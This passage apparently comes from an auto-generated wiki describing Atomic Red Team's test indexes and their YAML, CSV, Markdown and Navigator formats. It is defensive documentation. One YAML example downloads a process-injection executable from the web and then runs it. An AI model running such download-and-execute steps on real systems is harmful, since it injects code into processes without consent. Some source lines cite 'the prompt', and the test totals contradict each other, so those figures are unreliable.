    ArgName --> ArgDefault["default value"]
    
    Dependencies --> DepDesc["description"]
    Dependencies --> Prereq["prereq_command"]
    Dependencies --> GetPrereq["get_prereq_command"]
    
    Executor --> ExecName["name (command_prompt, sh, etc.)"]
    Executor --> Command["command"]
    Executor --> Cleanup["cleanup_command (optional)"]
    Executor --> Elevation["elevation_required (true/false)"]
```

Sources:
- [atomics/T1033/T1033.yaml]()
- [atomics/T1020/T1020.yaml]()
- [atomics/T1112/T1112.md]()

## Atomic Test Execution Flow

When executing an atomic test, the system follows this standard flow:

```mermaid
graph TD
    Start["Start Test Execution"] --> CheckDeps["Check Dependencies"]
    CheckDeps -->|"Dependencies Satisfied"| RunTest["Run Test Commands"]
    CheckDeps -->|"Dependencies Missing"| InstallDeps["Install Dependencies"]
    InstallDeps --> RunTest
    RunTest --> Cleanup["Run Cleanup Commands"]
    Cleanup --> End["End Test Execution"]
```

Sources:
- [atomics/T1218.011/T1218.011.md]()

## Atomic Test Indexing System

The Atomic Test Indexing System is a critical component that organizes all tests and makes them discoverable through various formats. It serves as the primary way for tools and users to locate specific tests based on different criteria.

### Indexing System Architecture

```mermaid
graph TD
    YAMLFiles["Atomic Test YAML Files"] --> IndexSys["Indexing System"]
    GUIDsFile["used_guids.txt"] --- IndexSys
    
    IndexSys --> MasterIndex["Master Index\n(index.yaml)"]
    
    MasterIndex --> PlatformIdx["Platform-Specific Indexes"]
    MasterIndex --> OutputFormats["Output Formats"]
    
    PlatformIdx --> WinIdx["Windows Index\n(windows-index.yaml)"]
    PlatformIdx --> LinuxIdx["Linux Index\n(linux-index.yaml)"]
    PlatformIdx --> MacOSIdx["macOS Index\n(macos-index.yaml)"]
    PlatformIdx --> CloudIdx["Cloud Index\n(iaas-index.yaml)"]
    
    OutputFormats --> CSVFiles["CSV Files\n(index.csv, windows-index.csv, etc.)"]
    OutputFormats --> MDFiles["Markdown Files\n(index.md, windows-index.md, etc.)"]
    OutputFormats --> NavLayers["Navigator Layers\n(art-navigator-layer.json, etc.)"]
    OutputFormats --> MatrixFiles["Matrix Files\n(matrix.md, windows-matrix.md, etc.)"]
```

Sources:
- [atomics/Indexes/index.yaml]()
- [atomics/Indexes/windows-index.yaml]()
- [atomics/Indexes/Indexes-CSV/index.csv]()
- [atomics/Indexes/Indexes-Markdown/index.md]()
- [atomics/Indexes/Attack-Navigator-Layers/art-navigator-layer.json]()
- [atomics/Indexes/Matrices/matrix.md]()

### Index File Formats

The repository provides multiple index formats to meet different needs:

| Format | File(s) | Purpose |
|--------|---------|---------|
| YAML | index.yaml, windows-index.yaml, etc. | Source of truth for index data |
| CSV | index.csv, windows-index.csv, etc. | Tabular format for spreadsheet use |
| Markdown | index.md, windows-index.md, etc. | Human-readable documentation |
| Navigator Layers | art-navigator-layer.json, etc. | ATT&CK Navigator visualization |
| Matrices | matrix.md, windows-matrix.md, etc. | Technique/tactic relationship tables |

Sources:
- [atomics/Indexes/Indexes-CSV/index.csv]()
- [atomics/Indexes/Indexes-Markdown/index.md]()
- [atomics/Indexes/Indexes-Markdown/windows-index.md]()
- [atomics/Indexes/Indexes-CSV/windows-index.csv]()
- [atomics/Indexes/Attack-Navigator-Layers/art-navigator-layer.json]()
- [atomics/Indexes/Attack-Navigator-Layers/art-navigator-layer-windows.json]()
- [atomics/Indexes/Matrices/matrix.md]()
- [atomics/Indexes/Matrices/windows-matrix.md]()

## Supporting Tools and Scripts

### GUID Management

Every atomic test has a unique GUID for consistent referencing. The system maintains these GUIDs through:

- **used_guids.txt**: Registry of all GUIDs currently in use
- **guid.py**: Script for generating and validating GUIDs

When new tests are created, the system automatically generates unique GUIDs not already in the registry.

### CI/CD Workflows

The repository uses GitHub Actions for automation:

| Workflow | Purpose |
|----------|---------|
| validate-atomics.yml | Validates atomic tests against schema specifications |
| generate-docs.yml | Generates documentation and updates indexes |
| assign-labels.yml | Manages PR labeling based on changes |

These workflows ensure that all contributions maintain consistency and quality standards.

Sources:
- [.github/workflows/generate-docs.yml]()
- [.github/workflows/validate-atomics.yml]()
- [.github/workflows/assign-labels.yml]()
- [atomic_red_team/guid.py]()

## Test Management and Documentation Generation

The documentation generation process ensures that all documentation is automatically derived from test definitions:

```mermaid
graph TD
    YAMLFiles["Atomic Test YAML Files"] --> Validation["Validation System"]
    Validation -->|"Valid Tests"| DocGen["Documentation Generator"]
    
    DocGen --> MDDocs["Markdown Documentation\n(T*.md)"]
    DocGen --> IdxFiles["Index Files"]
    DocGen --> NavLayers["ATT&CK Navigator Layers"]
    DocGen --> Matrices["ATT&CK Matrices"]
    
    IdxFiles --> CSVIdx["CSV Indexes"]
    IdxFiles --> MDIdx["Markdown Indexes"]
    IdxFiles --> YAMLIdx["YAML Indexes"]
    
    YAMLIdx --> PlatformSpecific["Platform-Specific\nIndexes"]
```

Sources:
- [.github/workflows/generate-docs.yml]()

## Cross-Platform Test Coverage

The repository organizes tests by platform to support testing across different environments:

| Platform | Index File | Approximate # of Tests |
|----------|------------|------------------------|
| Windows  | windows-index.yaml | 427+ |
| Linux    | linux-index.yaml | 143+ |
| macOS    | macos-index.yaml | 131+ |
| Cloud    | iaas-index.yaml | 89+ |
| Container| (various) | 42+ |
| **Total**| index.yaml | **1,726+** |

This organization allows users to easily locate tests applicable to their specific environment.

Sources:
- [atomics/Indexes/Indexes-CSV/index.csv]()
- [atomics/Indexes/Indexes-CSV/windows-index.csv]()
- [README.md]()

## Summary

The Atomic Red Team repository structure employs a well-organized system of test definitions, indices, and supporting tools that work together to provide a comprehensive framework for security testing. The core atomic test definitions are indexed in multiple formats, making them easily discoverable based on different criteria.

The repository's structure ensures that all tests are consistent, well-documented, and map properly to the MITRE ATT&CK framework, allowing security teams to effectively test and validate their defensive capabilities across different platforms and techniques.

---

# Page: Atomic Test Indexing System

# Atomic Test Indexing System

<details>
<summary>Relevant source files</summary>

The following files were used as context for generating this wiki page:

- [README.md](README.md)
- [atomics/Indexes/Attack-Navigator-Layers/art-navigator-layer-windows.json](atomics/Indexes/Attack-Navigator-Layers/art-navigator-layer-windows.json)
- [atomics/Indexes/Attack-Navigator-Layers/art-navigator-layer.json](atomics/Indexes/Attack-Navigator-Layers/art-navigator-layer.json)
- [atomics/Indexes/Indexes-CSV/index.csv](atomics/Indexes/Indexes-CSV/index.csv)
- [atomics/Indexes/Indexes-CSV/windows-index.csv](atomics/Indexes/Indexes-CSV/windows-index.csv)
- [atomics/Indexes/Indexes-Markdown/index.md](atomics/Indexes/Indexes-Markdown/index.md)
- [atomics/Indexes/Indexes-Markdown/windows-index.md](atomics/Indexes/Indexes-Markdown/windows-index.md)
- [atomics/Indexes/Matrices/matrix.md](atomics/Indexes/Matrices/matrix.md)
- [atomics/Indexes/Matrices/windows-matrix.md](atomics/Indexes/Matrices/windows-matrix.md)
- [atomics/Indexes/index.yaml](atomics/Indexes/index.yaml)
- [atomics/Indexes/windows-index.yaml](atomics/Indexes/windows-index.yaml)
- [atomics/T1112/T1112.md](atomics/T1112/T1112.md)
- [atomics/used_guids.txt](atomics/used_guids.txt)

</details>



The Atomic Test Indexing System is the central organizational structure that catalogs and manages all atomic tests within the Atomic Red Team framework. It provides a comprehensive indexing mechanism that categorizes tests by ATT&CK tactics, techniques, platforms, and other metadata, enabling efficient discovery and execution of relevant tests. This page explains the architecture, components, and workflows of the indexing system.

For information about the structure of individual atomic tests, see [Atomic Test Structure](#3). For details on how to create new tests, see [Creating New Atomic Tests](#7.1).

## Indexing System Architecture

The Atomic Test Indexing System is built around a hierarchical structure of index files that provide organization and access to atomic tests.

```mermaid
flowchart TD
    subgraph "Core Components"
        yaml["Atomic YAML Files\n(Source of Truth)"]
        guids["used_guids.txt\n(GUID Tracking)"]
        master["Master Index\n(index.yaml)"]
    end

    subgraph "Platform-Specific Indexes"
        windows["Windows Index\n(windows-index.yaml)"]
        linux["Linux Index\n(linux-index.yaml)"]
        macos["macOS Index\n(macos-index.yaml)"]
        iaas["Cloud Index\n(iaas-index.yaml)"]
    end

    subgraph "Index Formats"
        csv["CSV Indexes\n(index.csv, windows-index.csv, etc.)"]
        md["Markdown Indexes\n(index.md, windows-index.md, etc.)"]
        nav["ATT&CK Navigator Layers\n(art-navigator-layer.json, etc.)"]
        matrix["ATT&CK Matrices\n(matrix.md, windows-matrix.md, etc.)"]
    end

    yaml --> master
    guids --- master
    
    master --> windows
    master --> linux
    master --> macos
    master --> iaas
    
    master --> csv
    master --> md
    master --> nav
    master --> matrix
    
    windows --> csv
    linux --> csv
    macos --> csv
    iaas --> csv
    
    windows --> md
    linux --> md
    macos --> md
    iaas --> md
    
    windows --> nav
    linux --> nav
    macos --> nav
    iaas --> nav
    
    windows --> matrix
    linux --> matrix
    macos --> matrix
```

Sources: [atomics/Indexes/index.yaml](), [atomics/used_guids.txt](), [atomics/Indexes/windows-index.yaml]()

### Master Index

The master index (`index.yaml`) serves as the primary reference that aggregates all atomic tests across the entire repository. It organizes techniques by tactics and includes detailed information about each technique from the MITRE ATT&CK framework along with the associated atomic tests.

The master index follows this hierarchical structure:
- **Tactic** (e.g., defense-evasion)
  - **Technique** (e.g., T1055.011)
    - **Technique details** (metadata from MITRE ATT&CK)
    - **Atomic tests** (collection of tests for the technique)

This structure enables efficient navigation from tactics to techniques to individual atomic tests, providing a complete mapping to the ATT&CK framework.

Sources: [atomics/Indexes/index.yaml]()

### Platform-Specific Indexes

Platform-specific indexes are derived from the master index to facilitate targeting tests for specific platforms:

- **Windows Index** (`windows-index.yaml`): Windows-specific atomic tests
- **Linux Index** (`linux-index.yaml`): Linux-specific atomic tests
- **macOS Index** (`macos-index.yaml`): macOS-specific atomic tests
- **Cloud Index** (`iaas-index.yaml`): Cloud platform-specific atomic tests

These platform-specific indexes allow users to focus on tests relevant to their target environment, streamlining test selection and execution.

Sources: [atomics/Indexes/windows-index.yaml]()

### GUID Tracking

The system maintains a list of used GUIDs in the `used_guids.txt` file to ensure each atomic test has a unique identifier. This prevents conflicts and allows for precise reference to specific tests.

Sources: [atomics/used_guids.txt]()

## Index Output Formats

The indexing system generates multiple output formats to support different use cases and integration points.

```mermaid
flowchart TD
    master["Master Index\n(index.yaml)"]

    subgraph "Output Formats"
        csv["CSV Format\n- Tabular data\n- Machine-readable\n- Easy to filter"]
        md["Markdown Format\n- Human-readable\n- Web-friendly\n- Documentation"]
        nav["ATT&CK Navigator Layers\n- Visualization\n- Coverage mapping\n- Technique scoring"]
        matrix["ATT&CK Matrices\n- Tactical overview\n- Gap identification\n- Contribution guidance"]
    end

    master --> csv
    master --> md
    master --> nav
    master --> matrix

    users["Users / Security Teams"]
    tools["Testing Tools\n(e.g., Invoke-Atomic)"]
    viz["Visualization Tools\n(e.g., ATT&CK Navigator)"]

    csv --> tools
    md --> users
    nav --> viz
    matrix --> users
```

Sources: [atomics/Indexes/Indexes-CSV/index.csv](), [atomics/Indexes/Indexes-Markdown/index.md](), [atomics/Indexes/Attack-Navigator-Layers/art-navigator-layer.json](), [atomics/Indexes/Matrices/matrix.md]()

### CSV Format

CSV indexes provide a tabular representation of atomic tests with fields including:
- Tactic
- Technique ID
- Technique Name
- Test Number
- Test Name
- Test GUID
- Executor Name

This format is particularly useful for integration with other tools and scripts that can parse CSV files.

Example from `index.csv`:
```
Tactic,Technique #,Technique Name,Test #,Test Name,Test GUID,Executor Name
defense-evasion,T1055.011,Process Injection: Extra Window Memory Injection,1,Process Injection via Extra Window Memory (EWM) x64 executable,93ca40d2-336c-446d-bcef-87f14d438018,powershell
```

Sources: [atomics/Indexes/Indexes-CSV/index.csv](), [atomics/Indexes/Indexes-CSV/windows-index.csv]()

### Markdown Format

Markdown indexes provide a human-readable, hierarchical view of the atomic tests, organized by tactic and technique. They include links to the technique details and information about which tests are available for each technique.

Example from `index.md`:
```
# All Atomic Tests by ATT&CK Tactic & Technique
# defense-evasion
- [T1055.011 Process Injection: Extra Window Memory Injection](../../T1055.011/T1055.011.md)
  - Atomic Test #1: Process Injection via Extra Window Memory (EWM) x64 executable [windows]
```

Sources: [atomics/Indexes/Indexes-Markdown/index.md](), [atomics/Indexes/Indexes-Markdown/windows-index.md]()

### ATT&CK Navigator Layers

The indexing system generates ATT&CK Navigator layer files in JSON format that can be loaded into the MITRE ATT&CK Navigator. These provide a visual representation of test coverage across the ATT&CK matrix, with techniques scored based on the number of available tests.

The Navigator layers include:
- Overall layer (`art-navigator-layer.json`) covering all platforms
- Platform-specific layers (e.g., `art-navigator-layer-windows.json`)

These layers enable visual analysis of test coverage and identification of gaps in the test library.

Sources: [atomics/Indexes/Attack-Navigator-Layers/art-navigator-layer.json](), [atomics/Indexes/Attack-Navigator-Layers/art-navigator-layer-windows.json]()

### ATT&CK Matrices

Matrix files provide a tabular view of the ATT&CK matrix, showing which techniques have atomic tests and which need contributions. These matrices are organized by tactic (columns) and contain techniques (cells) with links to available tests.

Example from `matrix.md`:
```
# All Atomic Tests by ATT&CK Tactic & Technique
| initial-access | execution | persistence | ... |
|-----|-----|-----|-----|
| [External Remote Services](../../T1133/T1133.md) | [Scheduled Task/Job: Scheduled Task](../../T1053.005/T1053.005.md) | ... | ... |
```

Sources: [atomics/Indexes/Matrices/matrix.md](), [atomics/Indexes/Matrices/windows-matrix.md]()

## Atomic Test Structure Within the Index

The indexing system organizes atomic tests according to a specific structure that aligns with the MITRE ATT&CK framework and captures all necessary metadata for test execution.

```mermaid
flowchart TD
    technique["Technique Entry\n(e.g., T1055.011)"]
    
    technique --> techmeta["Technique Metadata\n- Name\n- Description\n- Platforms\n- Data sources\n- Detection guidance"]
    technique --> tests["Atomic Tests"]
    
    tests --> test["Atomic Test\n- Name\n- GUID\n- Description\n- Supported platforms"]
    
    test --> args["Input Arguments\n- Name\n- Description\n- Type\n- Default value"]
    test --> deps["Dependencies\n- Description\n- Prerequisite command\n- Get prerequisite command"]
    test --> executor["Executor\n- Type (cmd, powershell, sh, etc.)\n- Command\n- Cleanup command\n- Elevation required"]
```

Sources: [atomics/Indexes/index.yaml:102-135]()

Each atomic test within the index includes:

1. **Test Name**: A descriptive name for the test
2. **GUID**: A unique identifier for the test
3. **Description**: A textual description of what the test does
4. **Supported Platforms**: The operating systems/environments where the test can run
5. **Input Arguments**: Parameters that can be customized for the test
6. **Dependencies**: Prerequisites required for the test to run
7. **Executor**: Information about how to execute the test

Example from `index.yaml`:
```yaml
- name: Process Injection via Extra Window Memory (EWM) x64 executable
  auto_generated_guid: 93ca40d2-336c-446d-bcef-87f14d438018
  description: Hooks functions of main process to inject a payload via Extra Window Memory (EWM) injection technique
  supported_platforms:
  - windows
  input_arguments:
    arch:
      description: Architecture of payload. One of (x64, x86)
      type: string
      default: x64
    exe_binary:
      description: PE binary for EWM injection
      type: path
      default: PathToAtomicsFolder\T1055.011\bin\T1055.011_#{arch}.exe
  dependency_executor_name: powershell
  dependencies:
  - description: 'T1055.011x64.exe and payload must exist on disk at specified location (#{exe_binary} and #{payload_file})'
    prereq_command: 'if (Test-Path #{exe_binary}) {exit 0} else {exit 1}'
    get_prereq_command: |-
      New-Item -Type Directory (split-path #{exe_binary}) -ErrorAction ignore | Out-Null
      Invoke-WebRequest "https://github.com/redcanaryco/atomic-red-team/raw/master/atomics/T1055.011/bin/T1055.011_#{arch}.exe" -OutFile "#{exe_binary}" -UseBasicParsing
  executor:
    command: "#{exe_binary}"
    cleanup_command: Get-Process -Name Notepad -ErrorAction SilentlyContinue | Stop-Process -Force
    name: powershell
    elevation_required: false
```

Sources: [atomics/Indexes/index.yaml:102-135]()

## Index Coverage Statistics

The Atomic Test Indexing System provides comprehensive coverage of the MITRE ATT&CK framework, organizing tests across multiple platforms.

| Platform | Number of Tests |
|----------|----------------|
| Windows  | ~427 tests     |
| Linux    | ~143 tests     |
| macOS    | ~131 tests     |
| Cloud    | ~89 tests      |
| Container| ~42 tests      |

Sources: Derived from the mermaid diagrams in the prompt (Cross-Platform Testing and Documentation Generation)

## Using the Indexing System

The Atomic Test Indexing System can be utilized in several ways:

1. **Browsing Tests**: Users can browse tests by tactic and technique using the markdown indexes or matrices
2. **Filtering Tests**: Users can filter tests by platform, executor type, or other criteria using the CSV indexes
3. **Visualizing Coverage**: Users can load Navigator layers into the ATT&CK Navigator to visualize test coverage
4. **Execution Frameworks**: Tools like Invoke-Atomic can use the indexes to find and execute relevant tests

When using tools like Invoke-Atomic, the indexes provide the necessary metadata to locate, prepare, and execute atomic tests, including resolving dependencies and handling input arguments.

## Relationship to Other Systems

```mermaid
flowchart TD
    IndexSystem["Atomic Test Indexing System"]
    AtomicTests["Atomic Test Definitions"]
    ValidationSystem["Test Management & Validation"]
    DocGenSystem["Documentation Generation"]
    
    AtomicTests -->|"Defined in YAML"| IndexSystem
    IndexSystem -->|"Generate indexes"| DocGenSystem
    ValidationSystem -->|"Validate GUIDs"| IndexSystem
    ValidationSystem -->|"Ensure schema compliance"| AtomicTests
    
    subgraph "Execution"
        InvokeAtomic["Invoke-Atomic Tool"]
        ManualExec["Manual Execution"]
    end
    
    IndexSystem -->|"Provide test metadata"| InvokeAtomic
    IndexSystem -->|"Provide documentation"| ManualExec
```

The Atomic Test Indexing System integrates with:

1. **Atomic Test Definitions**: The source YAML files that define the individual tests
2. **Test Management & Validation**: Systems for validating tests and managing GUIDs
3. **Documentation Generation**: Systems for generating documentation from the indexes
4. **Execution Tools**: Tools like Invoke-Atomic that use the indexes to execute tests

Sources: Based on the first diagram in the prompt (Overall Repository Structure)

## Conclusion

The Atomic Test Indexing System is a fundamental component of the Atomic Red Team framework, providing the organizational structure that makes tests discoverable, executable, and maintainable. By organizing tests according to the MITRE ATT&CK framework and generating multiple output formats, the indexing system enables security teams to effectively use atomic tests for validating security controls and improving defensive posture.

---

# Page: Index Files and Formats

# Index Files and Formats

<details>
<summary>Relevant source files</summary>

The following files were used as context for generating this wiki page:

- [README.md](README.md)
- [atomics/Indexes/Attack-Navigator-Layers/art-navigator-layer-windows.json](atomics/Indexes/Attack-Navigator-Layers/art-navigator-layer-windows.json)
- [atomics/Indexes/Attack-Navigator-Layers/art-navigator-layer.json](atomics/Indexes/Attack-Navigator-Layers/art-navigator-layer.json)
- [atomics/Indexes/Indexes-CSV/index.csv](atomics/Indexes/Indexes-CSV/index.csv)
- [atomics/Indexes/Indexes-CSV/windows-index.csv](atomics/Indexes/Indexes-CSV/windows-index.csv)
- [atomics/Indexes/Indexes-Markdown/index.md](atomics/Indexes/Indexes-Markdown/index.md)
- [atomics/Indexes/Indexes-Markdown/windows-index.md](atomics/Indexes/Indexes-Markdown/windows-index.md)
- [atomics/Indexes/Matrices/matrix.md](atomics/Indexes/Matrices/matrix.md)
- [atomics/Indexes/Matrices/windows-matrix.md](atomics/Indexes/Matrices/windows-matrix.md)
- [atomics/Indexes/index.yaml](atomics/Indexes/index.yaml)
- [atomics/Indexes/windows-index.yaml](atomics/Indexes/windows-index.yaml)
- [atomics/T1112/T1112.md](atomics/T1112/T1112.md)
- [atomics/used_guids.txt](atomics/used_guids.txt)

</details>



## Purpose and Scope

This document describes the indexing system used by Atomic Red Team to organize, categorize, and make discoverable its collection of atomic tests. It covers the various index file formats (YAML, CSV, Markdown) and their relationships, as well as how these index files support test discovery and visualization tools like the ATT&CK Navigator. For information about atomic test structure and execution, see [Atomic Test Structure](#3) and [Test Execution Flow](#3.1).

## Index System Overview

The Atomic Red Team indexing system organizes test cases according to the MITRE ATT&CK framework. It uses YAML files as the source of truth, with the master index aggregating tests from all atomic test definitions. From this master index, platform-specific indexes are derived, and various output formats (CSV, Markdown, Navigator layers, matrices) are generated to support different use cases.

### Index System Architecture

```mermaid
flowchart TD
    subgraph "Sources"
        YAML["Atomic Test YAML Files"] 
        GUID["used_guids.txt"]
    end
    
    subgraph "Master Index"
        MasterIndex["index.yaml<br>(Primary Index)"]
    end
    
    subgraph "Platform Indexes"
        WindowsIndex["windows-index.yaml"]
        LinuxIndex["linux-index.yaml"]
        MacOSIndex["macos-index.yaml"]
        CloudIndex["iaas-index.yaml"]
    end
    
    subgraph "Output Formats"
        CSV["CSV Indexes<br>index.csv, windows-index.csv, etc."]
        MD["Markdown Indexes<br>index.md, windows-index.md, etc."]
        Nav["ATT&CK Navigator Layers<br>art-navigator-layer.json, etc."]
        Matrix["ATT&CK Matrices<br>matrix.md, windows-matrix.md, etc."]
    end
    
    YAML --> MasterIndex
    GUID -.-> MasterIndex
    
    MasterIndex --> WindowsIndex
    MasterIndex --> LinuxIndex
    MasterIndex --> MacOSIndex
    MasterIndex --> CloudIndex
    
    MasterIndex --> CSV
    MasterIndex --> MD
    MasterIndex --> Nav
    MasterIndex --> Matrix
    
    WindowsIndex --> CSV
    LinuxIndex --> CSV
    MacOSIndex --> CSV
    CloudIndex --> CSV
    
    WindowsIndex --> MD
    LinuxIndex --> MD
    MacOSIndex --> MD
    CloudIndex --> MD
    
    WindowsIndex --> Nav
    LinuxIndex --> Nav
    MacOSIndex --> Nav
    CloudIndex --> Nav
    
    WindowsIndex --> Matrix
    LinuxIndex --> Matrix
    MacOSIndex --> Matrix
```

Sources: [atomics/Indexes/index.yaml](), [atomics/used_guids.txt](), [atomics/Indexes/windows-index.yaml](), [atomics/Indexes/Indexes-CSV/index.csv](), [atomics/Indexes/Indexes-Markdown/index.md](), [atomics/Indexes/Attack-Navigator-Layers/art-navigator-layer.json](), [atomics/Indexes/Matrices/matrix.md]()

## Master Index File

The master index file (`index.yaml`) serves as the primary data source for the indexing system. It aggregates information from all atomic test YAML files and organizes them by ATT&CK tactic and technique.

### Master Index Structure

```mermaid
classDiagram
    class MasterIndex {
        tactic
        technique_id
        technique_metadata
        atomic_tests[]
    }
    
    class TechniqueMetadata {
        name
        description
        id
        x_mitre_platforms
        x_mitre_domains
        x_mitre_detection
        external_references[]
        kill_chain_phases[]
        ... other MITRE fields
    }
    
    class AtomicTest {
        name
        auto_generated_guid
        description
        supported_platforms[]
        input_arguments{}
        dependency_executor_name
        dependencies[]
        executor{}
    }
    
    MasterIndex "1" *-- "many" TechniqueMetadata
    TechniqueMetadata "1" *-- "many" AtomicTest
```

Sources: [atomics/Indexes/index.yaml:1-201]()

The master index file is structured as a YAML document with the following key components:

- **Technique Categorization**: Tests are organized by ATT&CK tactic (e.g., `defense-evasion`) and technique ID (e.g., `T1055.011`)
- **Technique Metadata**: Includes the complete MITRE ATT&CK technique information (description, platforms, detection, etc.)
- **Atomic Tests**: An array of all tests that implement a particular technique, containing test metadata, execution parameters, and platform support

Example from the master index:

```yaml
defense-evasion:
  T1055.011:
    technique:
      # MITRE ATT&CK technique metadata
      name: 'Process Injection: Extra Window Memory Injection'
      description: "Adversaries may inject malicious code into process via Extra Window Memory (EWM)..."
      # Other technique metadata fields
    atomic_tests:
    - name: Process Injection via Extra Window Memory (EWM) x64 executable
      auto_generated_guid: 93ca40d2-336c-446d-bcef-87f14d438018
      description: Hooks functions of main process to inject a payload via Extra Window Memory (EWM) injection technique
      supported_platforms:
      - windows
      input_arguments:
        # Input arguments
      dependency_executor_name: powershell
      dependencies:
        # Dependencies
      executor:
        # Executor configuration
```

Sources: [atomics/Indexes/index.yaml:1-136]()

## Platform-Specific Index Files

Platform-specific index files are derived from the master index to provide focused subsets of atomic tests for specific operating systems or environments. These files include:

- `windows-index.yaml`: Tests for Windows systems
- `linux-index.yaml`: Tests for Linux systems
- `macos-index.yaml`: Tests for macOS systems
- `iaas-index.yaml`: Tests for cloud infrastructure

Each platform-specific index maintains the same structure as the master index but only contains tests relevant to the specific platform.

### Platform Index Coverage

| Platform Index | Description | Approximate Test Count |
|----------------|-------------|------------------------|
| windows-index | Windows-specific atomic tests | 427 Tests |
| linux-index | Linux-specific atomic tests | 143 Tests |
| macos-index | macOS-specific atomic tests | 131 Tests |
| iaas-index | Cloud platform tests | 89 Tests |

Sources: [atomics/Indexes/windows-index.yaml]()

## Index File Formats

Atomic Red Team provides index files in multiple formats to serve different use cases. These formats include YAML, CSV, and Markdown.

### YAML Format

YAML is the primary format used for the source of truth in the indexing system. It provides a structured, hierarchical representation of the data that retains all the rich metadata from the MITRE ATT&CK framework and the atomic tests.

Key advantages of YAML format:
- Full fidelity representation of test metadata
- Hierarchical structure that mirrors the ATT&CK framework
- Machine-readable while still being human-readable
- Supports automation and tooling

Sources: [atomics/Indexes/index.yaml](), [atomics/Indexes/windows-index.yaml]()

### CSV Format

CSV (Comma-Separated Values) indexes provide a simplified, tabular representation of the atomic tests. CSV files are useful for spreadsheet analysis, simple filtering, and integration with tools that don't support YAML.

The CSV index format includes the following columns:

```
Tactic,Technique #,Technique Name,Test #,Test Name,Test GUID,Executor Name
```

Example:
```csv
defense-evasion,T1055.011,Process Injection: Extra Window Memory Injection,1,Process Injection via Extra Window Memory (EWM) x64 executable,93ca40d2-336c-446d-bcef-87f14d438018,powershell
```

CSV files are generated for both the master index (`index.csv`) and platform-specific indexes (e.g., `windows-index.csv`).

Sources: [atomics/Indexes/Indexes-CSV/index.csv:1-6](), [atomics/Indexes/Indexes-CSV/windows-index.csv:1-6]()

### Markdown Format

Markdown indexes provide human-readable documentation of the atomic tests organized by ATT&CK tactic and technique. These files are particularly useful for browsing the test library in GitHub or other Markdown-supporting interfaces.

The Markdown format organizes tests hierarchically:
- Grouped by ATT&CK tactic
- Listed under each technique
- Each atomic test entry includes:
  - Test name
  - Supported platforms (in brackets)
  - Link to the technique's detailed documentation

Example:
```markdown
# All Atomic Tests by ATT&CK Tactic & Technique
# defense-evasion
- [T1055.011 Process Injection: Extra Window Memory Injection](../../T1055.011/T1055.011.md)
  - Atomic Test #1: Process Injection via Extra Window Memory (EWM) x64 executable [windows]
```

Sources: [atomics/Indexes/Indexes-Markdown/index.md:1-23](), [atomics/Indexes/Indexes-Markdown/windows-index.md:1-23]()

## Visualization Formats

### ATT&CK Navigator Layers

ATT&CK Navigator layers are JSON files that provide a visual representation of the atomic test coverage across the MITRE ATT&CK matrix. These files can be imported into the MITRE ATT&CK Navigator tool to create heat maps and visualizations of test coverage.

```mermaid
flowchart TD
    MasterIndex["Master Index<br>index.yaml"] --> NavigatorGenerator["Navigator Layer<br>Generator"]
    WindowsIndex["Windows Index<br>windows-index.yaml"] --> NavigatorGenerator
    LinuxIndex["Linux Index<br>linux-index.yaml"] --> NavigatorGenerator
    MacOSIndex["macOS Index<br>macos-index.yaml"] --> NavigatorGenerator
    IaasIndex["Cloud Index<br>iaas-index.yaml"] --> NavigatorGenerator
    
    NavigatorGenerator --> MasterLayer["art-navigator-layer.json<br>(All Techniques)"]
    NavigatorGenerator --> WindowsLayer["art-navigator-layer-windows.json<br>(Windows Techniques)"]
    NavigatorGenerator --> LinuxLayer["art-navigator-layer-linux.json<br>(Linux Techniques)"]
    NavigatorGenerator --> MacOSLayer["art-navigator-layer-macos.json<br>(macOS Techniques)"]
    NavigatorGenerator --> IaaSLayer["art-navigator-layer-iaas.json<br>(Cloud Techniques)"]
```

The Navigator layer files include:
- Technique scores based on the number of tests
- Links to the corresponding atomic tests
- Customized visualization settings (color gradient, legends, etc.)

Example structure (simplified):
```json
{
  "name": "Atomic Red Team",
  "versions": {"attack": "16", "navigator": "5.1.0", "layer": "4.5"},
  "description": "Atomic Red Team MITRE ATT&CK Navigator Layer",
  "domain": "enterprise-attack",
  "techniques": [
    {
      "techniqueID": "T1055.011",
      "score": 1,
      "enabled": true,
      "links": [{"label": "View Atomic", "url": "..."}]
    },
    // More techniques...
  ]
}
```

Sources: [atomics/Indexes/Attack-Navigator-Layers/art-navigator-layer.json:1-50](), [atomics/Indexes/Attack-Navigator-Layers/art-navigator-layer-windows.json:1-50]()

### Matrix Files

Matrix files provide a tabular representation of atomic tests organized according to the ATT&CK matrix structure of tactics (columns) and techniques (cells). These Markdown files offer a visual way to browse the test library by ATT&CK tactic.

The matrices are available for:
- All platforms (`matrix.md`)
- Windows platform (`windows-matrix.md`)
- Linux platform (`linux-matrix.md`)
- macOS platform (`macos-matrix.md`)
- Cloud platforms (`iaas-matrix.md`)

Example matrix structure:
```markdown
# All Atomic Tests by ATT&CK Tactic & Technique
| initial-access | execution | persistence | privilege-escalation | defense-evasion | ... |
|---------------|-----------|-------------|---------------------|-----------------|-----|
| [Technique A](link) | [Technique B](link) | [Technique C](link) | [Technique D](link) | [Process Injection: Extra Window Memory Injection](../../T1055.011/T1055.011.md) | ... |
```

Sources: [atomics/Indexes/Matrices/matrix.md:1-9](), [atomics/Indexes/Matrices/windows-matrix.md:1-9]()

## GUID Management

Atomic test GUIDs (Globally Unique Identifiers) are used to uniquely identify each atomic test. The `used_guids.txt` file tracks all assigned GUIDs to prevent duplicates. This file is a simple text file with one GUID per line.

```
0f7c5301-6859-45ba-8b4d-1fac30fc31ed
0be2230c-9ab3-4ac2-8826-3199b9a0ebf8
...
```

Each atomic test in the YAML files references its GUID with the `auto_generated_guid` field:

```yaml
- name: Process Injection via Extra Window Memory (EWM) x64 executable
  auto_generated_guid: 93ca40d2-336c-446d-bcef-87f14d438018
```

Sources: [atomics/used_guids.txt:1-10](), [atomics/Indexes/index.yaml:102-103]()

## Index Data Flow and Relationships

The following diagram illustrates how data flows through the Atomic Red Team indexing system, from source files to various output formats:

```mermaid
flowchart TD
    AtomicTests["Atomic Test YAML Files<br>(Source of Truth)"] --> Parser["Index Parser/Generator"]
    UsedGUIDs["used_guids.txt<br>(GUID Tracking)"] --> Parser
    
    Parser --> MasterIndex["Master Index<br>(index.yaml)"]
    
    MasterIndex --> PlatformFilters["Platform Filters"]
    
    PlatformFilters --> WindowsIndex["Windows Index<br>(windows-index.yaml)"]
    PlatformFilters --> LinuxIndex["Linux Index<br>(linux-index.yaml)"]
    PlatformFilters --> MacOSIndex["macOS Index<br>(macos-index.yaml)"]
    PlatformFilters --> CloudIndex["Cloud Index<br>(iaas-index.yaml)"]
